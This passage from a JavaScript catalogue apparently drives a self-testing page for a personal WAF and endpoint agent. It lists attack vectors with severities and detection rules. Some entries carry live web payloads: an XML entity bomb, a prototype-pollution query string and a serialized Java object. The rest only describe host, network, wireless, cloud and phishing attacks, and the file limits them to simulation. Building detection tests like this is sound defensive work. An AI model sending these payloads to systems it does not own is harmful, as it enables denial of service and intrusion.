    probes: [{ m: 'POST', p: '/import', pl: '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol1 "&lol;&lol;&lol;">]><lolz>&lol1;</lolz>', ct: 'text/plain;charset=UTF-8', body: '{p}' }] });
  v({ id: 'parse-03', f: 'parse', n: 'Prototype pollution key', sev: 2, layer: 'WAF', rule: 'PROTO-001', mode: 'real',
    w: 'A __proto__ key that walks onto Object.prototype and changes every object after it.',
    probes: [{ m: 'GET', p: '/search?{p}', pl: '__proto__[isAdmin]=true' }] });
  v({ id: 'parse-04', f: 'parse', n: 'Java serialized object', sev: 3, layer: 'WAF', rule: 'DESER-001', mode: 'real',
    w: 'A serialized stream a trusting deserializer rebuilds into an object graph of the attacker\u2019s choosing.',
    probes: [{ m: 'POST', p: '/login', pl: 'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==', ct: 'application/json', body: '{"session":"{j}"}' }] });
  v({ id: 'parse-05', f: 'parse', n: 'JSON deep nesting', sev: 1, layer: 'APP', rule: null, mode: 'real',
    w: 'Thousands of nested arrays: a cheap way to burn a parser\u2019s stack, and a real crash for some.',
    probes: [{ m: 'POST', p: '/login', pl: '[[[[…]]]]', ct: 'application/json', body: '{p}', note: 'The runner builds 5,000 levels for this one.' }] });

  /* ---------------------------------------------------------------- Endpoint & host (4) - simulation only */
  v({ id: 'host-01', f: 'host', n: 'Process injection into a running program', sev: 3, layer: 'APP', rule: 'process_injection', mode: 'sim',
    why: 'It needs to run code inside another process on the endpoint. His Windows agent catches it (rule process_injection); this page only sends HTTP.',
    probes: [{ m: 'LOCAL', p: 'CreateRemoteThread → notepad.exe', q: 'write shellcode into a foreign process', v: 'B', l: 'APP', s: '.94' }] });
  v({ id: 'host-02', f: 'host', n: 'LSASS credential dump', sev: 3, layer: 'APP', rule: 'lsass_access', mode: 'sim',
    why: 'Reading LSASS memory happens on the machine, not over HTTP. The endpoint agent watches the handle request.',
    probes: [{ m: 'LOCAL', p: 'OpenProcess(LSASS) + MiniDumpWriteDump', q: 'dump credentials from memory', v: 'B', l: 'APP', s: '.96' }] });
  v({ id: 'host-03', f: 'host', n: 'Run-key persistence', sev: 2, layer: 'APP', rule: 'startup_persistence', mode: 'sim',
    why: 'A registry write on the endpoint. The agent watches the Run keys; a web request cannot touch them.',
    probes: [{ m: 'LOCAL', p: 'HKCU\\...\\Run\\updater = C:\\Users\\Public\\u.exe', q: 'add a startup entry', v: 'B', l: 'APP', s: '.92' }] });
  v({ id: 'host-04', f: 'host', n: 'Fileless PowerShell payload', sev: 3, layer: 'APP', rule: 'encoded_powershell', mode: 'sim',
    why: 'It runs as a local process with an encoded command line; the endpoint agent\u2019s process scan is what sees it.',
    probes: [{ m: 'LOCAL', p: 'powershell -enc <base64>', q: 'run without touching disk', v: 'B', l: 'APP', s: '.95' }] });

  /* ---------------------------------------------------------------- Network & infrastructure (5) - simulation only */
  v({ id: 'net-01', f: 'net', n: 'Port scan of an external host', sev: 2, layer: 'APP', rule: null, mode: 'sim',
    why: 'Scanning anything but his own machine is exactly what this project refuses to do. Against his own gateway the honest test is a single port probe, not a sweep.',
    probes: [{ m: 'NET', p: 'TCP SYN 1-1024 → target', q: 'find listening services', v: 'B', l: 'APP', s: '.88' }] });
  v({ id: 'net-02', f: 'net', n: 'ARP cache poisoning', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'It needs a second device on the same LAN answering ARP. A sandbox with one interface cannot show it.',
    probes: [{ m: 'NET', p: 'gratuitous ARP: gateway IP → attacker MAC', q: 'become the router', v: 'B', l: 'APP', s: '.90' }] });
  v({ id: 'net-03', f: 'net', n: 'DNS spoofing', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'Answering a DNS query faster than the real resolver needs control of the path to a resolver he does not run.',
    probes: [{ m: 'NET', p: 'forged A record for lab.sentinel.local', q: 'redirect the name', v: 'B', l: 'APP', s: '.89' }] });
  v({ id: 'net-04', f: 'net', n: 'TLS downgrade / interception', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'A man-in-the-middle needs to sit between two hosts. Pointing a client at his own gateway proves nothing about the wire.',
    probes: [{ m: 'NET', p: 'strip STARTTLS, present a self-signed cert', q: 'read the session', v: 'B', l: 'APP', s: '.91' }] });
  v({ id: 'net-05', f: 'net', n: 'Route hijack (BGP prefix)', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'Announcing someone else\u2019s prefix is an attack on the internet\u2019s routing, and it is illegal to try. Simulation only, always.',
    probes: [{ m: 'NET', p: 'announce 203.0.113.0/24 with a shorter AS path', q: 'take the traffic', v: 'B', l: 'APP', s: '.93' }] });

  /* ---------------------------------------------------------------- Wireless (3) - simulation only */
  v({ id: 'wifi-01', f: 'wifi', n: 'Deauthentication flood', sev: 2, layer: 'APP', rule: null, mode: 'sim',
    why: 'It needs a radio in monitor mode next to the access point. Sending frames is illegal off his own network and impossible from this sandbox.',
    probes: [{ m: 'RF', p: '802.11 deauth ×200 to the AP', q: 'drop every client', v: 'B', l: 'APP', s: '.87' }] });
  v({ id: 'wifi-02', f: 'wifi', n: 'Evil twin access point', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'A second AP with the same SSID, to harvest the handshake. Simulation only: it needs a radio and someone\u2019s device.',
    probes: [{ m: 'RF', p: 'SSID "Thertix-Lab" on channel 6, captive portal', q: 'collect credentials', v: 'B', l: 'APP', s: '.89' }] });
  v({ id: 'wifi-03', f: 'wifi', n: 'WPA handshake capture', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'Capturing a four-way handshake needs monitor mode and a client connecting. Offline cracking of his own network is legal but not a web test.',
    probes: [{ m: 'RF', p: 'capture EAPOL 4-way, crack offline', q: 'recover the PSK', v: 'B', l: 'APP', s: '.86' }] });

  /* ---------------------------------------------------------------- Cloud & supply chain (4) - simulation only */
  v({ id: 'cloud-01', f: 'cloud', n: 'Public cloud storage bucket', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'It needs a bucket in someone\u2019s cloud account. His platform stores its data in Supabase with row-level security, not in an open bucket.',
    probes: [{ m: 'CLOUD', p: 'GET https://<bucket>.s3.amazonaws.com/?list-type=2', q: 'list the objects', v: 'B', l: 'APP', s: '.88' }] });
  v({ id: 'cloud-02', f: 'cloud', n: 'Leaked cloud key in a repository', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'The finding is a key committed to a repo he owns; scanning GitHub for other people\u2019s keys is out of scope for this project.',
    probes: [{ m: 'CLOUD', p: 'grep the git history for AKIA…', q: 'find a live key', v: 'B', l: 'APP', s: '.90' }] });
  v({ id: 'cloud-03', f: 'cloud', n: 'Typosquatted package install', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'It needs publishing a lookalike package to a public registry, which is an attack on everyone who installs it. Never run from here.',
    probes: [{ m: 'CLOUD', p: 'npm i expresss (postinstall beacon)', q: 'run code on install', v: 'B', l: 'APP', s: '.92' }] });
  v({ id: 'cloud-04', f: 'cloud', n: 'Open Firebase / Supabase table', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'Checking whether his Supabase anon key can read a table is a real test, but it needs his project URL and key, which are not in this page and must not be.',
    probes: [{ m: 'CLOUD', p: 'GET /rest/v1/security_events?select=* with anon key', q: 'read every row', v: 'B', l: 'APP', s: '.85' }] });

  /* ---------------------------------------------------------------- Social engineering (2) - simulation only */
  v({ id: 'social-01', f: 'social', n: 'Credential-harvesting login clone', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'It targets a person, not a server. Building a working clone to phish someone is the crime itself, so this one is described and never built.',
    probes: [{ m: 'HUMAN', p: 'copy /login, POST credentials to attacker', q: 'harvest a password', v: 'B', l: 'APP', s: '.94' }] });
  v({ id: 'social-02', f: 'social', n: 'QR code pointing at a lookalike host', sev: 2, layer: 'APP', rule: null, mode: 'sim',
    why: 'The attack is the message and the QR image. There is no request to his gateway to send, so a "result" here would be invented.',
    probes: [{ m: 'HUMAN', p: 'QR → https://thertix-login.example', q: 'move the victim off-site', v: 'B', l: 'APP', s: '.83' }] });

  return { FAMILIES: FAMILIES, VECTORS: V };
});
